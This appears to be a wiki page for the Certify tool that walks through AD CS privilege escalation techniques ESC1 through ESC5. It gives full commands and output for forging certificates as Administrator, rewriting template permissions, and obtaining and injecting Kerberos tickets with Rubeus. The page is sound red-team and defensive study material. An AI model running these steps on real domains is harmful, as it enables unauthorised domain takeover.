In June 2021, [Will Schroeder](https://x.com/harmj0y) and [Lee Chagolla-Christensen](https://x.com/tifkin_) released a paper on Active Directory Certificate Services (AD CS) called [Certified Pre-Owned](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf). The white-paper featured a range of  *privilege escalation techniques* dubbed **ESC1** through **ESC8**, which has since grown to include **16** distinct privilege escalation techniques due to the contributions of multiple researchers.

In May 2022, Microsoft introduced a concept known as *Strong Certificate Mapping*, which implemented a security extension for certificate templates that includes the security identifier (SID) of the requesting user. This was done to combat [Certifried (CVE-2022–26923)](https://research.ifcr.dk/certifried-active-directory-domain-privilege-escalation-cve-2022-26923-9e098fe298f4), and was initially released in a compatibility mode that allowed "Weak Certificate Mapping" until February 2025, after which the mode has switched to full enforcement. Unless explicitly downgraded, every environment should be considered in full enforcement mode.

This git page seeks to help you understand the different privilege escalation techniques and showcase how you can carry out the relevant attack scenarios using Certify.

# ESC1 - Misconfigured 'Client Authentication' Templates
ESC1 is a misconfiguration in Active Directory Certificate Services (AD CS), which stems from overly permissive certificate template settings. At its core, ESC1 allows an attacker with low privileges to request a certificate that impersonates another user — including highly privileged accounts like Domain Admins.

The vulnerability arises when a certificate template allows users to specify arbitrary Subject Alternative Names (SANs) during the enrollment process. If the template also permits client authentication (an Extended Key Usage that enables logon via certificates), a low-privileged user can request a certificate which can authenticate as another user via Kerberos PKINIT, allowing the attacker to compromise any other user in the environment.

According to [Certified Pre-Owned](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf), the following criteria comprise an ESC1 vulnerability:
- The enterprise CA grants enrollment rights to the attacker-controlled user.
  - Otherwise, the user would be unable to request any certificates from the CA.
- The certificate template grants enrollment rights to the attacker-controlled user.
  - Otherwise, the user would be unable to request certificates based on the specific template.
- The "manager approval" feature is disabled for the certificate template.
  - Otherwise, a "CA Manager" would have to manually review and approve the certificate request.
- The "authorized signature" feature is disabled for the certificate template.
  - Otherwise, an enrollment agent would need to sign the certificate request on behalf of the requester.
- The certificate template defines an Extended Key Usage (EKU) that enables client authentication.
  - `Client Authentication` (`1.3.6.1.5.5.7.3.2`)
  - `PKINIT Client Authentication` (`1.3.6.1.5.2.3.4`)
  - `Smart Card Logon` (`1.3.6.1.4.1.311.20.2.2`)
  - `Any Purpose` (`2.5.29.37.0`)
  - `Subordinate CA` (No EKUs)
- The certificate template allows the attacker-controlled user to specify arbitrary subject details.
  - Otherwise, the user can only request certificates for itself, and cannot impersonate others.

We can search for certificate templates with these conditions using the `enum-templates --filter-vulnerable` command from Certify. For more information about the command and its parameters, please refer to the [Command Overview](1-‐-Command-Overview) page.

```diff
> Certify.exe enum-templates --filter-enabled --filter-vulnerable --hide-admins

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Find certificate templates
[*] Using the search base 'CN=Configuration,DC=corp,DC=local'
[*] Classifying vulnerabilities in the context of built-in low-privileged domain groups.

[*] Listing info about the enterprise certificate authority 'CORP-CA01-CA'

    ...

[*] Enabled certificate templates found using the current filter parameters:

    Template Name                         : CustomUser
    Enabled                               : True
    Publishing CAs                        : ca01.corp.local\CORP-CA01-CA
    Schema Version                        : 2
    Validity Period                       : 1 year
    Renewal Period                        : 6 weeks
+   Certificate Name Flag                 : ENROLLEE_SUPPLIES_SUBJECT
    Enrollment Flag                       : INCLUDE_SYMMETRIC_ALGORITHMS, PUBLISH_TO_DS
+   Manager Approval Required             : False
+   Authorized Signatures Required        : 0
+   Extended Key Usage                    : Client Authentication, Encrypting File System, Secure Email
    Certificate Application Policies      : Client Authentication, Encrypting File System, Secure Email
    Vulnerabilities
+     ESC1                                : The template has client authentication and allows enrollees to supply subject.
    Permissions
      Enrollment Permissions
+       Enrollment Rights           : CORP\Domain Users               S-1-5-21-976219687-1556195986-4104514715-513
      Object Control Permissions

Certify completed in 00:00:00.5971265
```

Once we have identified a vulnerable ESC1 certificate template that our attacker-controlled user has enrollment rights for, we can request a certificate based on the template, and include a Subject Alternative Name (SAN) for a target user that we want to impersonate (e.g. `Administrator`). 

This can be done using the `request` command from Certify. The SAN can be in either of the formats `UserPrincipalName` (`--upn`) or `DnsName` (`--dns`). For environments where *Strong Certificate Mapping* is enabled, the security identifier (SID) of the target user must also be supplied with the `--sid` parameter.

```
> Certify.exe request --ca ca01.corp.local\CORP-CA01-CA --template CustomUser --upn Administrator --sid S-1-5-21-976219687-1556195986-4104514715-500

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Request a certificate

[*] Current user context    : CORP\lowpriv
[*] No subject name specified, using current context as subject.

[*] Template                : CustomUser
[*] Subject                 : CN=lowpriv, OU=Users, OU=Corp, DC=corp, DC=local
[*] Subject Alt Name(s)     : Administrator
[*] Sid Extension           : S-1-5-21-976219687-1556195986-4104514715-500

[*] Certificate Authority   : ca01.corp.local\CORP-CA01-CA
[*] CA Response             : The certificate has been issued.
[*] Request ID              : 1

[*] Certificate (PFX)       :

MIACAQMwgAYJKoZIhvcNAQcBoIAkgASCA+gwgDCABgkqh...

Certify completed in 00:00:04.1147192
```

When the certificate has been issued, it is printed to the console in a base64-encoded format. The format is supported by [Rubeus](https://github.com/GhostPack/Rubeus) and can be used to authenticate as the target user with the `asktgt` command by setting the `/certificate:` parameter to the output certificate.

```
> Rubeus.exe asktgt /user:Administrator /certificate:MIACAQMwgAYJKoZIhvcNAQcBoIAkgASCA+gwgDCABgkqh... /ptt

   ______        _
  (_____ \      | |
   _____) )_   _| |__  _____ _   _  ___
  |  __  /| | | |  _ \| ___ | | | |/___)
  | |  \ \| |_| | |_) ) ____| |_| |___ |
  |_|   |_|____/|____/|_____)____/(___/

  v2.0.2

[*] Action: Ask TGT

[*] Using PKINIT with etype rc4_hmac and subject: CN=lowpriv, OU=Users, OU=Corp, DC=corp, DC=local
[*] Building AS-REQ (w/ PKINIT preauth) for: 'corp.local\Administrator'
[*] Using domain controller: 10.10.10.10:88
[+] TGT request successful!
[*] base64(ticket.kirbi):

      doIGcjCCBm6gAwIBBaEDAgEWooIFfzCCBXthggV3MIIFc6ADAgEFoQ8bDU1FR0FLRUsuTE9DQUyiIjAg
      ...
[+] Ticket successfully imported!

  ServiceName              :  krbtgt/corp.local
  ServiceRealm             :  CORP.LOCAL
  UserName                 :  Administrator
  UserRealm                :  CORP.LOCAL
  StartTime                :  30/06/2025 18.13.10
  EndTime                  :  01/07/2025 04.13.10
  RenewTill                :  07/07/2025 18.13.10
  Flags                    :  name_canonicalize, pre_authent, initial, renewable, forwardable
  KeyType                  :  rc4_hmac
  Base64(key)              :  wAFNZlLQrfb4N92MQjR1fw==
  ASREP (key)              :  16C90B51B01389B03C92F422EFBFF805
```

Since the `/ptt` parameter was supplied to [Rubeus](https://github.com/GhostPack/Rubeus) when requesting the TGT, the ticket has been injected into the Kerberos ticket list, and we should be able to authenticate as the target user and access systems that the target user has access to.

```pwsh
> Invoke-Command -ComputerName DC01 -ScriptBlock {whoami}
CORP\Administrator
```

# ESC2 - Misconfigured 'Any Purpose' Templates
ESC2 is a misconfiguration in Active Directory Certificate Services (AD CS), which stems from excessively broad Extended Key Usages (EKUs). Specifically, if a certificate template has been configured with the `Any Purpose` (`2.5.29.37.0`) EKU or as a `Subordinate CA` (No EKUs), the certificate can be used in place of any other EKU without restrictions.

According to [Certified Pre-Owned](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf), the following criteria comprise an ESC2 vulnerability:
- The enterprise CA grants enrollment rights to the attacker-controlled user.
  - Otherwise, the user would be unable to request any certificates from the CA.
- The certificate template grants enrollment rights to the attacker-controlled user.
  - Otherwise, the user would be unable to request certificates based on the specific template.
- The "manager approval" feature is disabled for the certificate template.
  - Otherwise, a "CA Manager" would have to manually review and approve the certificate request.
- The "authorized signature" feature is disabled for the certificate template.
  - Otherwise, an enrollment agent would need to sign the certificate request on behalf of the requester.
- The certificate template defines an Extended Key Usage (EKU) that has no restrictions.
  - `Any Purpose` (`2.5.29.37.0`)
  - `Subordinate CA` (No EKUs)

We can search for certificate templates with these conditions using the `enum-templates --filter-vulnerable` command from Certify. For more information about the command and its parameters, please refer to the [Command Overview](1-‐-Command-Overview) page.

```diff
> Certify.exe enum-templates --filter-enabled --filter-vulnerable --hide-admins

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Find certificate templates
[*] Using the search base 'CN=Configuration,DC=corp,DC=local'
[*] Classifying vulnerabilities in the context of built-in low-privileged domain groups.

[*] Listing info about the enterprise certificate authority 'CORP-CA01-CA'

    ...

[*] Enabled certificate templates found using the current filter parameters:

    Template Name                         : CustomAnyPurpose
    Enabled                               : True
    Publishing CAs                        : ca01.corp.local\CORP-CA01-CA
    Schema Version                        : 2
    Validity Period                       : 1 year
    Renewal Period                        : 6 weeks
    Certificate Name Flag                 : SUBJECT_ALT_REQUIRE_UPN, SUBJECT_ALT_REQUIRE_EMAIL, SUBJECT_REQUIRE_EMAIL, SUBJECT_REQUIRE_DIRECTORY_PATH
    Enrollment Flag                       : INCLUDE_SYMMETRIC_ALGORITHMS, PUBLISH_TO_DS, AUTO_ENROLLMENT
+   Manager Approval Required             : False
+   Authorized Signatures Required        : 0
+   Extended Key Usage                    : Any Purpose
    Certificate Application Policies      : Any Purpose
    Vulnerabilities
+     ESC2                                : The template has the 'Any Purpose' EKU.
    Permissions
      Enrollment Permissions
+       Enrollment Rights           : CORP\Domain Users               S-1-5-21-976219687-1556195986-4104514715-513
      Object Control Permissions

Certify completed in 00:00:00.6948033
```

Since the certificate can be used for any purpose, it is possible to use it as a `Certificate Request Agent` (`Enrollment Agent`) and mimic the abuse scenario for [ESC3](#esc3---misconfigured-certificate-request-agent-templates).

The main difference between ESC2 and ESC3 is that the EKUs for the `Enrollment Agent` certificates are different (`Any Purpose` / `Subordinate CA` vs `Certificate Request Agent`). While both allow enrollment on-behalf-of other users for any schema version 1 template, they require their own EKU to be present in the `Required Application Policies` for a schema version 2 (or above) template.

# ESC3 - Misconfigured 'Certificate Request Agent' Templates
ESC3 is a misconfiguration in Active Directory Certificate Services (AD CS), which stems from a dangerous Extended Key Usage (EKU). Specifically, if a certificate template has been configured with the `Certificate Request Agent` (`1.3.6.1.4.1.311.20.2.1`) EKU, the certificate can be used to sign certificate requests "on-behalf-of" other users.

The abuse scenario is a two-step process:
1. Request and obtain a `Certificate Request Agent` (`Enrollment Agent`) certificate.
2. Use the `Enrollment Agent` certificate to request certificates on behalf of other users.

## The 'Enrollment Agent' Certificate
According to [Certified Pre-Owned](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf), the following criteria comprise an ESC3 vulnerability:
- The enterprise CA grants enrollment rights to the attacker-controlled user.
  - Otherwise, the user would be unable to request any certificates from the CA.
- The certificate template grants enrollment rights to the attacker-controlled user.
  - Otherwise, the user would be unable to request certificates based on the specific template.
- The "manager approval" feature is disabled for the certificate template.
  - Otherwise, a "CA Manager" would have to manually review and approve the certificate request.
- The "authorized signature" feature is disabled for the certificate template.
  - Otherwise, an enrollment agent would need to sign the certificate request on behalf of the requester.
- The certificate template defines the `Certificate Request Agent` (`1.3.6.1.4.1.311.20.2.1`) Extended Key Usage (EKU).

We can search for certificate templates with these conditions using the `enum-templates --filter-vulnerable` command from Certify. For more information about the command and its parameters, please refer to the [Command Overview](1-‐-Command-Overview) page.

```diff
> Certify.exe enum-templates --filter-enabled --filter-vulnerable --hide-admins

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Find certificate templates
[*] Using the search base 'CN=Configuration,DC=corp,DC=local'
[*] Classifying vulnerabilities in the context of built-in low-privileged domain groups.

[*] Listing info about the enterprise certificate authority 'CORP-CA01-CA'

    ...

[*] Enabled certificate templates found using the current filter parameters:

    Template Name                         : CustomEnrollmentAgent
    Enabled                               : True
    Publishing CAs                        : ca01.corp.local\CORP-CA01-CA
    Schema Version                        : 2
    Validity Period                       : 1 year
    Renewal Period                        : 6 weeks
    Certificate Name Flag                 : SUBJECT_ALT_REQUIRE_UPN
    Enrollment Flag                       : INCLUDE_SYMMETRIC_ALGORITHMS, PUBLISH_TO_DS, AUTO_ENROLLMENT
+   Manager Approval Required             : False
+   Authorized Signatures Required        : 0
+   Extended Key Usage                    : Certificate Request Agent
    Certificate Application Policies      : Certificate Request Agent
    Vulnerabilities
+     ESC3                                : The template has the 'Certificate Request Agent' EKU.
    Permissions
      Enrollment Permissions
+       Enrollment Rights           : CORP\Domain Users               S-1-5-21-976219687-1556195986-4104514715-513
      Object Control Permissions
```

Once we have identified a vulnerable ESC3 certificate template that our attacker-controlled user has enrollment rights for, we can request a certificate based on the template. This can be done using the `request` command from Certify.

```
> Certify.exe request --ca ca01.corp.local\CORP-CA01-CA --template CustomEnrollmentAgent

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Request a certificate

[*] Current user context    : CORP\lowpriv
[*] No subject name specified, using current context as subject.

[*] Template                : CustomEnrollmentAgent
[*] Subject                 : CN=lowpriv, OU=Users, OU=Corp, DC=corp, DC=local

[*] Certificate Authority   : ca01.corp.local\CORP-CA01-CA
[*] CA Response             : The certificate has been issued.
[*] Request ID              : 1

[*] Certificate (PFX)       :

MIACAQMwgAYJKoZIhvcNAQcBoIAkgASCA+gwgDCABgkqh...

Certify completed in 00:00:03.7984153
```

When the certificate has been issued, it is printed to the console in a base64-encoded format. This will be used in the next step.

## The 'On-Behalf-Of' Certificate
According to [Certified Pre-Owned](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf), the following criteria comprise an "on-behalf-of" enrollable template:
- The enterprise CA does not implement enrollment agent restrictions.
  - Otherwise, the attacker-controlled user most likely cannot act as an enrollment agent.
- The enterprise CA grants enrollment rights to the attacker-controlled user.
  - Otherwise, the user would be unable to request any certificates from the CA.
- The certificate template grants enrollment rights to the attacker-controlled user.
  - Otherwise, the user would be unable to request certificates based on the specific template.
- The "manager approval" feature is disabled for the certificate template.
  - Otherwise, a "CA Manager" would have to manually review and approve the certificate request.
- The certificate template adheres to one of the following conditions depending on its schema version.
  - It has schema version 1 (which has no concept of issuance requirements / authorized signatures).
  - It has schema version 2 (or above) and a `Required Application Policy` matching the EKU of the enrollment agent.
- The certificate template defines an Extended Key Usage (EKU) that enables client authentication.
  - `Client Authentication` (`1.3.6.1.5.5.7.3.2`)
  - `PKINIT Client Authentication` (`1.3.6.1.5.2.3.4`)
  - `Smart Card Logon` (`1.3.6.1.4.1.311.20.2.2`)
  - `Any Purpose` (`2.5.29.37.0`)
  - `Subordinate CA` (No EKUs)

We can search for certificate templates with these conditions using the `enum-templates --filter-request-agent` command from Certify. For more information about the command and its parameters, please refer to the [Command Overview](1-‐-Command-Overview) page.

Please note that according to [this blogpost](https://posts.specterops.io/certificates-and-pwnage-and-patches-oh-my-8ae0f4304c1d), if the enrollment agent certificate has **both** the `Certificate Request Agent` and the `Any Purpose` EKUs, it can only act as an enrollment agent (i.e. enroll "on-behalf-of" other users) for certificate templates that have schema version 1.

```diff
> Certify.exe enum-templates --filter-enabled --filter-request-agent --hide-admins

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Find certificate templates
[*] Using the search base 'CN=Configuration,DC=corp,DC=local'
[*] Classifying vulnerabilities in the context of built-in low-privileged domain groups.

[*] Listing info about the enterprise certificate authority 'CORP-CA01-CA'

    ...

[*] Enabled certificate templates found using the current filter parameters:

    Template Name                         : User
    Enabled                               : True
    Publishing CAs                        : ca01.corp.local\CORP-CA01-CA
+   Schema Version                        : 1
    Validity Period                       : 1 year
    Renewal Period                        : 6 weeks
    Certificate Name Flag                 : SUBJECT_ALT_REQUIRE_UPN, SUBJECT_ALT_REQUIRE_EMAIL, SUBJECT_REQUIRE_EMAIL, SUBJECT_REQUIRE_DIRECTORY_PATH
    Enrollment Flag                       : INCLUDE_SYMMETRIC_ALGORITHMS, PUBLISH_TO_DS, AUTO_ENROLLMENT
    Manager Approval Required             : False
    Authorized Signatures Required        : 0
    Extended Key Usage                    : Client Authentication, Encrypting File System, Secure Email
    Certificate Application Policies      : <null>
    Permissions
      Enrollment Permissions
+       Enrollment Rights           : CORP\Domain Users               S-1-5-21-976219687-1556195986-4104514715-513
      Object Control Permissions

    Template Name                         : CitrixUser
    Enabled                               : True
    Publishing CAs                        : ca01.corp.local\CORP-CA01-CA
+   Schema Version                        : 2
    Validity Period                       : 1 year
    Renewal Period                        : 6 weeks
    Certificate Name Flag                 : SUBJECT_ALT_REQUIRE_UPN, SUBJECT_ALT_REQUIRE_EMAIL, SUBJECT_REQUIRE_EMAIL, SUBJECT_REQUIRE_DIRECTORY_PATH
    Enrollment Flag                       : INCLUDE_SYMMETRIC_ALGORITHMS, PUBLISH_TO_DS, AUTO_ENROLLMENT
    Manager Approval Required             : False
+   Authorized Signatures Required        : 1
+   Required Application Policies         : Certificate Request Agent
    Extended Key Usage                    : Client Authentication, Encrypting File System, Secure Email
    Certificate Application Policies      : Client Authentication, Encrypting File System, Secure Email
    Permissions
      Enrollment Permissions
+       Enrollment Rights           : CORP\Domain Users               S-1-5-21-976219687-1556195986-4104514715-513
      Object Control Permissions

Certify completed in 00:00:00.5921058
```

Once we have identified a suitable certificate template that our attacker-controlled user has enrollment rights for, we can use the enrollment agent certificate to sign our certificate request and enroll "on-behalf-of" another user (e.g. `Administrator`). This can be done using the `request-agent` command from Certify.

```
> Certify.exe request-agent --ca ca01.corp.local\CORP-CA01-CA --template User --target Administrator --agent-pfx MIACAQMwgAYJKoZIhvcNAQcBoIAkgASCA+gwgDCABgkqh...

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Request a certificate (on behalf of another user)

[*] Current user context    : CORP\lowpriv

[*] Template                : User
[*] On Behalf Of            : Administrator

[*] Certificate Authority   : ca01.corp.local\CORP-CA01-CA
[*] CA Response             : The certificate has been issued.
[*] Request ID              : 2

[*] Certificate (PFX)       :

MIACAQMwgAYJKoZIhvcNAQcBoIAkgASCA+gwgDCABgkqh...

Certify completed in 00:00:03.6793432
```

When the certificate has been issued, it is printed to the console in a base64-encoded format. The format is supported by [Rubeus](https://github.com/GhostPack/Rubeus) and can be used to authenticate as the target user with the `asktgt` command by setting the `/certificate:` parameter to the output certificate.

```
> Rubeus.exe asktgt /user:Administrator /certificate:MIACAQMwgAYJKoZIhvcNAQcBoIAkgASCA+gwgDCABgkqh... /ptt

   ______        _
  (_____ \      | |
   _____) )_   _| |__  _____ _   _  ___
  |  __  /| | | |  _ \| ___ | | | |/___)
  | |  \ \| |_| | |_) ) ____| |_| |___ |
  |_|   |_|____/|____/|_____)____/(___/

  v2.0.2

[*] Action: Ask TGT

[*] Using PKINIT with etype rc4_hmac and subject: CN=Administrator, CN=Users, DC=corp, DC=local
[*] Building AS-REQ (w/ PKINIT preauth) for: 'corp.local\Administrator'
[*] Using domain controller: 10.10.10.10:88
[+] TGT request successful!
[*] base64(ticket.kirbi):

      doIGcjCCBm6gAwIBBaEDAgEWooIFfzCCBXthggV3MIIFc6ADAgEFoQ8bDU1FR0FLRUsuTE9DQUyiIjAg
      ...
[+] Ticket successfully imported!

  ServiceName              :  krbtgt/corp.local
  ServiceRealm             :  CORP.LOCAL
  UserName                 :  Administrator
  UserRealm                :  CORP.LOCAL
  StartTime                :  30/06/2025 18.56.43
  EndTime                  :  01/07/2025 04.56.43
  RenewTill                :  07/07/2025 18.56.43
  Flags                    :  name_canonicalize, pre_authent, initial, renewable, forwardable
  KeyType                  :  rc4_hmac
  Base64(key)              :  mszQzkAMushj5bpH/N0lYA==
  ASREP (key)              :  17CC8F0AA0F4AC67F4CD7B7AF6DF989F
```

Since the `/ptt` parameter was supplied to [Rubeus](https://github.com/GhostPack/Rubeus) when requesting the TGT, the ticket has been injected into the Kerberos ticket list, and we should be able to authenticate as the target user and access systems that the target user has access to.

```pwsh
> Invoke-Command -ComputerName DC01 -ScriptBlock {whoami}
CORP\Administrator
```

# ESC4 - Vulnerable Certificate Template Access Control
ESC4 is a misconfiguration in Active Directory Certificate Services (AD CS), which stems from overly permissive access controls on certificate template domain objects. Specifically, if a principal has the privileges to control the attributes of a certificate template object, they can modify the template to match the abuse criteria for any of the following escalation techniques:
- [ESC1](#esc1---misconfigured-client-authentication-templates), [ESC2](#esc2---misconfigured-any-purpose-templates), [ESC3](#esc3---misconfigured-certificate-request-agent-templates), [ESC9](#esc9---security-extension-disabled-on-certificate-template), [ESC13](#esc13---authentication-mechanism-assurance-ama), and [ESC15](#esc15---ekuwu-application-policy-injection).

According to [Certified Pre-Owned](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf), any of the following rights, when misconfigured, comprise an ESC4 vulnerability:
| Right | Description |
| ----- | ------ |
| `Owner` | The principal has implicit full control of the object and can edit any property. |
| `Full Control` | The principal has full control of the object and can edit any property. |
| `Write Property` | The principal has generic write on the object and can edit any property. |
| `Write Owner` | The principal can change the owner of the object. |
| `Write Dacl` | The principal can modify the access controls of the object. |

We can search for certificate templates with misconfigured access controls using the `enum-templates --filter-vulnerable` command from Certify. For more information about the command and its parameters, please refer to the [Command Overview](1-‐-Command-Overview) page.

```diff
> Certify.exe enum-templates --filter-enabled --filter-vulnerable --hide-admins

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Find certificate templates
[*] Using the search base 'CN=Configuration,DC=corp,DC=local'
[*] Classifying vulnerabilities in the context of built-in low-privileged domain groups.

[*] Listing info about the enterprise certificate authority 'CORP-CA01-CA'

    ...

[*] Certificate templates found using the current filter parameters:

    Template Name                         : CustomInsecure
    Enabled                               : True
    Publishing CAs                        : ca01.corp.local\CORP-CA01-CA
    Schema Version                        : 2
    Validity Period                       : 1 year
    Renewal Period                        : 6 weeks
    Certificate Name Flag                 : NONE
    Enrollment Flag                       : INCLUDE_SYMMETRIC_ALGORITHMS, PEND_ALL_REQUESTS, PUBLISH_TO_DS
    Manager Approval Required             : False
    Authorized Signatures Required        : 0
    Extended Key Usage                    : Server Authentication
    Certificate Application Policies      : Server Authentication
    Vulnerabilities
+     ESC4                                : The template has insecure delegated permissions.
    Permissions
      Enrollment Permissions
      Object Control Permissions
+       Owner                       : NT AUTHORITY\Authenticated Users   S-1-5-11
+       Full Control                : NT AUTHORITY\Authenticated Users   S-1-5-11
+       Write Owner                 : NT AUTHORITY\Authenticated Users   S-1-5-11
+       Write Dacl                  : NT AUTHORITY\Authenticated Users   S-1-5-11
+       Write Property              : NT AUTHORITY\Authenticated Users   S-1-5-11

Certify completed in 00:00:00.6049527
```

As seen in the `Object Control Permissions` section, arbitrary principals can have delegated rights on certificate template objects. The abuse scenario for this vulnerability can vary depending on the delegated permission, but the overall idea is to modify a template so it can facilitate another escalation technique and then carrying out the abuse scenario for the respective technique.

## Full Control / Write Property
If a principal has `Full Control` or `Write Property` rights, they have the ability to edit any property on the certificate template domain object, making it fairly straight foward to obtain the desirable abuse scenario conditions.

We need to perform the following steps to modify the certificate template to allow the [ESC1](#esc1---misconfigured-client-authentication-templates) abuse scenario.
- Ensure that our principal has enrollment rights. This can be granted/revoked using the following Certify command:
  - `Certify.exe manage-template --template <template> --enroll <sid>`
- Ensure that manager approval is disabled. This can be toggled on/off using the following Certify command:
  - `Certify.exe manage-template --template <template> --manager-approval`
- Ensure that authorized signatures are disabled. This can be set using the following Certify command:
  - `Certify.exe manage-template --template <template> --authorized-signatures 0`
- Ensure that the template supports client authentication. This can be toggled on/off using the following Certify command:
  - `Certify.exe manage-template --template <template> --client-auth --pkinit-auth --smartcard-logon`
- Ensure that the enrollees can supply subject details. This can be toggled on/off using the following Certify command:
  - `Certify.exe manage-template --template <template> --supply-subject`

For more information about the `manage-template` command and its parameters, please refer to the [Command Overview](1-‐-Command-Overview) page.

```diff
> Certify.exe enum-templates --filter-enabled --filter-vulnerable --hide-admins

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Find certificate templates
[*] Using the search base 'CN=Configuration,DC=corp,DC=local'
[*] Classifying vulnerabilities in the context of built-in low-privileged domain groups.

[*] Listing info about the enterprise certificate authority 'CORP-CA01-CA'

    ...

[*] Certificate templates found using the current filter parameters:

    Template Name                         : CustomInsecure
    Enabled                               : True
    Publishing CAs                        : ca01.corp.local\CORP-CA01-CA
    Schema Version                        : 2
    Validity Period                       : 1 year
    Renewal Period                        : 6 weeks
+   Certificate Name Flag                 : ENROLLEE_SUPPLIES_SUBJECT
    Enrollment Flag                       : INCLUDE_SYMMETRIC_ALGORITHMS, PUBLISH_TO_DS
+   Manager Approval Required             : False
+   Authorized Signatures Required        : 0
+   Extended Key Usage                    : Client Authentication, Server Authentication
    Certificate Application Policies      : Client Authentication, Server Authentication
    Vulnerabilities
+     ESC1                                : The template has a client authentication EKU and allows enrollees to supply subject.
      ESC4                                : The template has insecure delegated permissions.
    Permissions
      Enrollment Permissions
+       All Extended Rights         : NT AUTHORITY\Authenticated Users   S-1-5-11
      Object Control Permissions
        Owner                       : NT AUTHORITY\Authenticated Users   S-1-5-11
        Full Control                : NT AUTHORITY\Authenticated Users   S-1-5-11
        Write Owner                 : NT AUTHORITY\Authenticated Users   S-1-5-11
        Write Dacl                  : NT AUTHORITY\Authenticated Users   S-1-5-11
        Write Property              : NT AUTHORITY\Authenticated Users   S-1-5-11
        
Certify completed in 00:00:00.6256944
```

Once the template fits the abuse criteria for [ESC1](#esc1---misconfigured-client-authentication-templates), it is possible to carry out the respective abuse scenario.

## Owner / Write Dacl
If a principal has `Owner` or `Write Dacl` rights, they can modify the access controls of the certificate template domain object.

This can be leveraged to grant a principal the `Write Property` right using the following Certify command:
- `Certify.exe manage-template --template <template> --write-property <sid>`

```diff
> Certify.exe manage-template --template CustomInsecure --write-property S-1-5-11

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Manage a certificate template
[*] Using the search base 'CN=Configuration,DC=corp,DC=local'

[*] Attempting to toggle security permissions on the CA.
[*] Successfully modified the certificate template.

Certify completed in 00:00:00.1995684
```

Now that we have obtained `Write Property` rights, we can circle back to [Full Control / Write Property](#full-control--write-property).

## Write Owner
If a principal has `Write Owner` rights, they can modify the owner of the certificate template domain object.

This can be leveraged to grant a principal the `Owner` right using the following Certify command:
- `Certify.exe manage-template --template <template> --owner <sid>`

```diff
> Certify.exe manage-template --template CustomInsecure --owner S-1-5-11

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Manage a certificate template
[*] Using the search base 'CN=Configuration,DC=corp,DC=local'

[*] Attempting to toggle security permissions on the CA.
[*] Successfully modified the certificate template.

Certify completed in 00:00:00.1802428
```

Now that we have obtained `Owner` rights, we can circle back to [Owner / Write Dacl](owner--write-dacl).

# ESC5 - Vulnerable PKI Object Access Control
ESC5 is a misconfiguration in Active Directory Certificate Services (AD CS), which stems from overly permissive access controls on PKI-related domain objects. Specifically, if a principal has the privileges to control a PKI-related domain object, they can potentially compromise the object and elevate their privileges in the domain. The severity of this vulnerability depends largely on the vulnerable object type.

According to [Certified Pre-Owned](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf), the following object types, if misconfigured, can comprise an ESC5 vulnerability:
- The CA server's computer domain object
- The CA server's RPC/DCOM server
- Any descendant object in the PKI container (`CN=Public Key Services,CN=Services,CN=Configuration,DC=CORP,DC=LOCAL`)
